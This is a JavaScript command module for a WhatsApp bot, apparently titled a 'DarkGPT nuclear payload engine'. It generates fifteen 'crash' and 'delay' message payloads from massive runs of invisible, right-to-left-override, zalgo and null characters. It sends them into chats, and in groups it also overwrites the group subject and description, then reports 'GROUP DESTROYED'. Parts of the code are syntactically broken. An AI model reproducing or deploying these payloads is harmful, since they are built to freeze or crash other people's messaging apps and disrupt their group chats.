function digits(v) { return String(v || "").split(":")[0].replace(/\D/g, ""); }
function normList(list) { if (!Array.isArray(list)) return []; return list.map(x => digits(x)); }

function getAllParticipantIds(p) {
  const ids = new Set();
  const add = (v) => { const d = digits(v); if (d) ids.add(d); };
  add(p.id); add(p.lid); add(p.phoneNumber); add(p.jid); add(p.pn);
  if (p.id) add(String(p.id).split(":")[0].split("@")[0]);
  if (p.lid) add(String(p.lid).split(":")[0].split("@")[0]);
  return ids;
}

function getAllSenderIds(m, sender) {
  const ids = new Set();
  const add = (v) => { const d = digits(v); if (d) ids.add(d); };
  add(sender); add(m?.sender); add(m?.key?.participant); add(m?.key?.participantAlt); add(m?.key?.remoteJidAlt);
  return ids;
}

function isPairedOwner(sock, ids) {
  if (!sock?.user) return false;
  return ids.has(digits(sock.user.id)) || (digits(sock.user.lid) && ids.has(digits(sock.user.lid)));
}

function isMainOwner(ids, config) {
  const list = [...(config?.mainOwner  []), process.env.MAIN_OWNER  "", process.env.OWNER_NUMBER || ""].map(digits).filter(Boolean);
  for (const id of ids) if (list.includes(id)) return true;
  return false;
}

function isAnyOwner(sock, m, sender, config) {
  if (m?.key?.fromMe || m?.fromMe) return true;
  if (m?.isOwner) return true;
  const ids = getAllSenderIds(m, sender);
  return isPairedOwner(sock, ids) || isMainOwner(ids, config);
}

async function antibanDelay(sock, from, m, delayMs = 1500) {
  await new Promise(r => setTimeout(r, delayMs));
}

// ==========================================
// DARKGPT NUCLEAR PAYLOAD ENGINE (20 VARIATIONS)
// ==========================================
function generateAdvancedPayload(type) {
  const invisible = "\u2063";
  const voidSeq = "\u2061\u2062\u2063\u2064\u2065\u2066\u2067\u2068\u2069";
  const zalgo = "\u030D\u030E\u0304\u0305\u033F\u034F";
  const rtl = "\u202E";

  const payloads = {
    "DELAY-DX": { text: invisible.repeat(5000) + " [DELAY-DX]", type: "delay" },
    "CRASH-WA": { text: (rtl + voidSeq).repeat(1000) + " [CRASH-WA]", type: "crash" },
    "CRASH-MSG": { text: (zalgo + "\uFEFF").repeat(2000) + " [CRASH-MSG]", type: "crash" },
    "DELAY-HARD": { text: invisible.repeat(15000) + zalgo.repeat(500), type: "delay" },
    "DELAY-BTN": { text: "\u200B\u200C\u200D".repeat(5000) + " [BTN-LAG]", type: "delay" },
    "DELAY-PURE": { text: "\u2060".repeat(10000), type: "delay" },
    "DELAY-INVIS": { text: "\u2061\u2062".repeat(8000), type: "delay" },
    "DELAY-ANDRO": { text: "\u202E" + invisible.repeat(4000), type: "delay" },
    "CRASH-VIS": { text: (rtl + zalgo).repeat(1500), type: "crash" },
    "CRASH-INT": { text: "\u0000".repeat(100) + voidSeq.repeat(1000), type: "crash" },
    "CRASH-CALL": { text: "📞" + voidSeq.repeat(2000), type: "crash" },
    "CRASH-HOME": { text: (rtl + "\uFEFF" + voidSeq).repeat(1200), type: "crash" },
    "IOS-BUG": { text: "\u202E\u202F\u2063".repeat(3000), type: "crash" },
    "ANDRO-BUG": { text: "\u034F\u2061".repeat(5000), type: "crash" },
    "GROUP-BUG": {
        description: (rtl + voidSeq).repeat(1000),
        subject: "💀 " + invisible.repeat(500) + " [VOID]",
        text: (zalgo + voidSeq).repeat(1500),
        type: "group"
    }
  };

  return payloads[type] || payloads["DELAY-DX"];
}

module.exports = {
  name: "bug-menu",
  aliases: ["bugg", "androidbugg", "iosbugg", "groupbugg", "delay-dx", "crash-wa", "crash-msg", "delay-hard", "delay-btn", "delay-pure", "delay-invis", "delay-andro", "crash-vis", "crash-int", "crash-call", "crash-home", "ios-bug", "andro-bug", "group-bug"],
  desc: "Comprehensive Android/iOS/Group Bug Suite",
  category: "Bug",
  ownerOnly: false,
  execute: async (a, b, c) => {if (a && a.sock) { ({ sock, m, args = [], from, sender, isOwner, config, reply, number } = a); }
    else { sock = a; m = b; const ctx = c  {}; args = ctx.args  []; from = ctx.from  m?.chat  m?.from; sender = ctx.sender  m?.sender; isOwner = ctx.isOwner  m?.isOwner; config = ctx.config; reply = ctx.reply || m?.reply; number = ctx.number; }
    if (!reply) reply = async (txt) => await sock.sendMessage(from, { text: txt }, { quoted: m });
    if (!config) config = { mainOwner: [] };

    const cmd = (m?.text || "").split(" ")[0].toUpperCase().replace(".", "");
    const chat = from;

    // Mapping all menu aliases to the payload generator
    const bugMap = {
      "DELAY-DX": "DELAY-DX", "CRASH-WA": "CRASH-WA", "CRASH-MSG": "CRASH-MSG", "DELAY-HARD": "DELAY-HARD",
      "DELAY-BTN": "DELAY-BTN", "DELAY-PURE": "DELAY-PURE", "DELAY-INVIS": "DELAY-INVIS", "DELAY-ANDRO": "DELAY-ANDRO",
      "CRASH-VIS": "CRASH-VIS", "CRASH-INT": "CRASH-INT", "CRASH-CALL": "CRASH-CALL", "CRASH-HOME": "CRASH-HOME",
      "IOS-BUG": "IOS-BUG", "ANDRO-BUG": "ANDRO-BUG", "GROUP-BUG": "GROUP-BUG"
    };

    const bugType = bugMap[cmd] || (args[0] ? bugMap[args[0].toUpperCase()] : null);

    if (!bugType) {
      return reply("> ╭┈〔 𝙰𝙽𝙳𝚁𝙾 𝙱𝚄𝙶 〕\n> ┆𖤍╭────↯\n> ┃𖤍│ ᖫ 𝚅𝙸𝚂𝙱𝙻𝙴 𝙱𝚄𝙶 ᖭ\n> ┃𖤍│ ╰━➤ 𝙳𝙴𝙻𝙰𝚈 𝚇 𝙲𝚁𝙰𝚂𝙷\n> ┃𖤍│➣ .𝙳𝙴𝙻𝙰𝚈-𝙳𝚇\n> ┃𖤍│➣ .𝙲𝚁𝙰𝚂𝙷-𝚆𝙰\n> ┃𖤍│➣ .𝙲𝚁𝙰𝚂𝙷-𝙼𝚂𝙶\n> ┃𖤍│➣ .𝙳𝙴𝙻𝙰𝚈-𝙷𝙰𝚁𝙳\n> ┃𖤍│\n> ┃𖤍│ ᖫ 𝙸𝙽𝚅𝙸𝚂𝙱𝙻𝙴 𝙱𝚄𝙶 ᖭ\n> ┃𖤍│ ╰━➤ 𝙳𝙴𝙻𝙰𝚈 𝙸𝙽𝚅𝙸𝚂\n> ┃𖤍│➣ .𝙳𝙴𝙻𝙰𝚈-𝙱𝚃𝙽\n> ┃𖤍│➣ .𝙳𝙴𝙻𝙰𝚈-𝙿𝚄𝚁𝙴\n> ┃𖤍│➣ .𝙳𝙴𝙻𝙰𝚈-𝙸𝙽𝚅𝙸𝚂\n> ┃𖤍│➣ .𝙳𝙴𝙻𝙰𝚈-𝙰𝙽𝙳𝚁𝙾\n> ┃𖤍│\n> ┃𖤍│ ᖫ 𝚅𝙸𝚂𝙱𝙻𝙴 𝙱𝚄𝙶 ᖭ\n> ┃𖤍│ ╰━➤ 𝙲𝚁𝙰𝚂Ｈ 𝙷𝙾𝙼𝙴\n> ┃𖤍│➣ .𝙲𝚁𝙰𝚂𝙷-𝚅𝙸𝚂\n> ┃𖤍│➣ .𝙲𝚁𝙰𝚂𝙷-𝙸𝙽𝚃\n> ┃𖤍│➣ .𝙲𝚁𝙰𝚂𝙷-𝙲𝙰𝙻𝙻\n> ┃𖤍│➣ .𝙲𝚁𝙰𝚂𝙷-𝙷𝙾𝙼𝙴\n> ┆𖤍╰────↯\n> ╰┄┄┄┄┄┄┄┄┄┄┄┄┄〩\n\n> ╭┈〔 𝙱𝚄𝙶 𝙼𝙴𝙽𝚄 〕\n> ┆𖤍╭────↯\n> ┃𖤍│ → 𝙱𝚄𝙶 𝙵𝙴𝙰𝚃𝚄𝚁𝙴\n> ┃𖤍│➣ .𝙸𝙾𝚂-𝙱𝚄𝙶\n> ┃𖤍│➣ .𝙰𝙽𝙳𝚁𝙾-𝙱𝚄𝙶\n> ┃𖤍│➣ .𝙶𝚁𝙾𝚄𝙿-𝙱𝚄𝙶\n> ┆𖤍╰────↯\n> ╰┄┄┄┄┄┄┄┄┄┄┄┄┄〩");
    }

    const payload = generateAdvancedPayload(bugType);

    if (bugType === "GROUP-BUG") {
      if (!chat?.endsWith("@g.us")) return reply("❌ Group bug requires a group chat.");
      const senderIds = getAllSenderIds(m, sender);
      let metadata;
      try { metadata = await sock.groupMetadata(chat); } catch { return reply("⚠️ Metadata Error."); }
      let isAdmin = m?.isAdmin || metadata.participants.some(p => {
        const pIds = getAllParticipantIds(p);
        return (p.admin === "admin" || p.admin === "superadmin") && [...senderIds].some(id => pIds.has(id));
      });

      if (!isAdmin && !isAnyOwner(sock, m, sender, config)) return reply("⛔ Admin/Owner only.");

      await antibanDelay(sock, from, m, 1000);
      try {
        await sock.groupUpdateDescription(chat, payload.description);
        await sock.groupUpdateSubject(chat, payload.subject);
        await sock.sendMessage(chat, { text: payload.text }, { quoted: m });
        return reply("✅ GROUP DESTROYED");
      } catch (e) { return reply("⚠️ Partial failure."); }
    } else {
      // Standard Message Bugs
      await antibanDelay(sock, from, m, 500);
      await sock.sendMessage(chat, { text: payload.text }, { quoted: m });
      return reply(✅ ${bugType} Deployed Successfully.);
    }
  }
};
`
    let sock, m, args, from, sender, isOwner, config, reply, number;
